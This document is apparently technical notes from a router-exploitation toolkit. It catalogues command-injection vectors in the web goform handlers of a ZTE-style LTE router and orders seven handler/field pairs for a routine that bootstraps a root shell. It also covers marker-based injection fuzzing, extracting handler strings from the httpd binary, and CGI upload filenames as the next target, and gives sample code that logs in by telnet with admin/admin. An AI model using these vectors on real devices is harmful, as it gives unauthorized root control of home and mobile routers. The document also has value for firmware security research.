# Injection vectors: every goform that pastes a field into a shell

Goal: never be without a shell because one handler is missing. The unit's own
web UI names every handler it calls, so the channel list is read out of it
instead of guessed.

## Where the list comes from

The SPA loads `js/main.js`, which requires `service.js`. That file is a plain
static asset: no login, no session, no device write. Fetched from the unit:

```text
GET /js/main.js     -> require.config + module list
GET /js/service.js  -> every call the UI makes, shape:
                       {isTest:o, goformId:"NAME", field:t.field, ...}
```

`specs/webui/goforms-from-service-js.json` is the machine record of what that
fetch found (59 handlers with their fields). Re-run the same two GETs on another
variant and diff it; a build with a different `js/config/<DEVICE>/` keeps the
same service surface.

## The table

`zlts20.shell.INJECT_VECTORS`, tried in this order by `bootstrap_shell` until a
shell answers. `changes` is what the write leaves behind, because only the first
entry is inert by construction.

| # | goform | field | what it leaves behind |
|---|--------|-------|-----------------------|
| 1 | `REMOVE_WHITE_SITE` | `ids` | nothing, the id cannot exist (measured live) |
| 2 | `GOFORM_HTTPSHARE_CHECK_FILE` | `path_SD_CARD` | nothing, the handler only tests a path |
| 3 | `EDIT_HOSTNAME` | `hostname` | hostname of a mac that is not on the lan |
| 4 | `DEL_DEVICE` | `hostname` | nothing, no such client |
| 5 | `ADD_WHITE_SITE` | `site` | one whitelist row named `bootstrap` |
| 6 | `ADD_WHITE_SITE` | `name` | one whitelist row named after the command |
| 7 | `USSD_PROCESS` | `USSD_send_number` | one USSD attempt on the network |

Every value is `prefix + template % cmd`, so the single-shot chain that the DEMO
build needs still fits: `ids="1 $(a)$(b)…"`. A build that answers no handler at
all reports all seven with what each left behind, and no transport is claimed.

Candidates deliberately NOT used, though their fields reach a shell on some
builds: `SET_WIFI_SSID*` (renames the network), `SEND_SMS` (sends a real SMS),
`saveTsw`/`SAVE_TIME_LIMITED` (changes parental-control times), `SET_NETWORK`
(drops the data link). They are last-resort material for an offline unit only.

## Still unexplored

- `/cgi-bin/*` upload paths (`sys_update`, `fw_update`, `httpshare`): no path or
  exec control found from the UI, so nothing to inject through yet.
- TR-069 `Download` of a flipped config: the cleanest path of all, but gated on
  the export/restore field names, which are not pinned.
- `send_at_tools` with `url=<AT>`: reaches the vendor AT parser, not a shell, and
  the only shell-starting verb seen (`AT+ZTELNET`) runs the stock telnetd.

## Going further on a variant

1. Fetch `/js/main.js` and `/js/service.js` from the unit, grep `goformId`.
2. For each handler whose field is free text, add an entry with an inert extra
   and a `changes` line that says exactly what it writes.
3. Never add one without that line: these are real goforms, not read commands.

## What the UI does not show (measured 2026-12-04)

The SPA is not the endpoint surface. The unit's httpd carries its own handler
table, so the census was taken from the binary on the box, not from the UI.

How, with only a root shell (no file transfer needed):

```text
netstat -ltnp | grep ':80 '      -> 726/goahead
ls -l /proc/726/exe              -> /bin/goahead  (336272 bytes)
grep -a -o -E '[A-Z][A-Z0-9]*_[A-Z0-9_]+' /bin/goahead | sort -u
```

That is `zlts20.census.station_handlers(shell)`; `census.pull()` copies the
binary over TFTP when the rodata context is needed (the unit has no base64, od
or hexdump, and `cat` over telnet corrupts it - TFTP with an md5 check is the
only clean path found).

Numbers on the DEMO build: 287 handler strings in the binary, 144 ids called by
the SPA, 164 that the UI never calls.

### Tested with a marker, no exec found

`census.fuzz()` posts `$(touch /tmp/<tag>_<field>)` in every candidate field of
a handler, then looks for the marker on the unit. A marker file cannot be faked
by a handler that merely echoes its input, so this is proof, not inference. The
same call against `REMOVE_WHITE_SITE` creates its marker, which is the control
that the pipeline works.

Handlers probed, 14 to 32 field names each, all negative:

```text
URL_FILTER_ADD      URL_FILTER_ADD_1   HTTPSHARE_FILE_RENAME  NEW_NAME_SD_CARD
SET_MESSAGE_CENTER  TZ_SET_MTU         SAVE_SCHEDULE_REBOOT   SET_WEB_LANGUAGE
PBM_CONTACT_ADD     WLAN_SET_STA_CON   WIFI_STA_CONTROL       TZ_POST_ROUTE
TZ_SET_SELECT_PLATFORM   PINT_DIAGNOSTICS_START
tz_tcpdump          trace_star         export_information     HTTPSHARE_NEW
HTTPSHARE_DEL       send_at_tools      TZ_START_INFORMATION   tz_export_diagnosis
GOFORM_HTTPSHARE_CHECK_FILE
```

Two of those are worth keeping in mind even though they did not shell here:
`export_information` succeeded anonymously and named a path it wrote, and
`send_at_tools` dropped the connection exactly like an injection does (it feeds
the AT parser, not a shell).

### Shell templates in the binary, and why they are not reachable here

The binary contains real command builders: `mv %s %s`, `rm -rf %s`, `touch %s`,
`ln -sf %s %s`, `sed -i ... %s`, `tar xf %s`, `iptables-restore < %s`,
`openssl enc -d -aes256 -k %s -in %s -out %s`. They belong to the config
export/restore and log-collection paths, whose inputs are paths the firmware
composes itself, and to the CGI upload routes: `cgi-bin/sys_update/`,
`cgi-bin/upload/`, `cgi-bin/fw_update/`, `cgi-bin/export_update/`,
`cgi-bin/export_tcpdump/`, `cgi-bin/httpshare/`.

Those routes are dead on this build: `/etc_ro/cgi-bin` does not exist, so the
spawn path (`CGI process file does not exist`) cannot be reached. On a build
that ships them, the filename in a `multipart/form-data` POST is the thing to
test first, since it lands in the `mv`/`tar`/`touch` commands above.

### The whitelist array

`census.whitelist_from(binary)` extracts the names the httpd's
`zte_goform_whitelist_check` exempts:

```text
SET_WEB_LANGUAGE  LOGIN  LOGOUT  ENTER_PIN  TZ_ENTER_PUK
GOFORM_HTTPSHARE_CHECK_FILE  HTTPSHARE_ENTERFOLD  HTTPSHARE_FILE_RENAME
HTTPSHARE_NEW  HTTPSHARE_DEL  TZ_UNLOCK_PLMN  SET_DEVICE_MODE  REBOOT_DEVICE
```

Do not read that as "these need no login": in the anonymous probes above many
handlers outside the array answered too, so session gating is not per-handler
on this build. What the array does govern is the check the httpd logs as
`zte_goform_whitelist_check`.

### Re-running this on another unit

```python
from zlts20 import census, shell
sh = shell.TelnetShell("192.168.1.1", port=4719); sh.connect("admin", "admin")
print(len(census.station_handlers(sh)))            # binary side, no transfer
print(census.fuzz(client, sh, ["SOME_HANDLER"]))   # proof, /tmp only
```
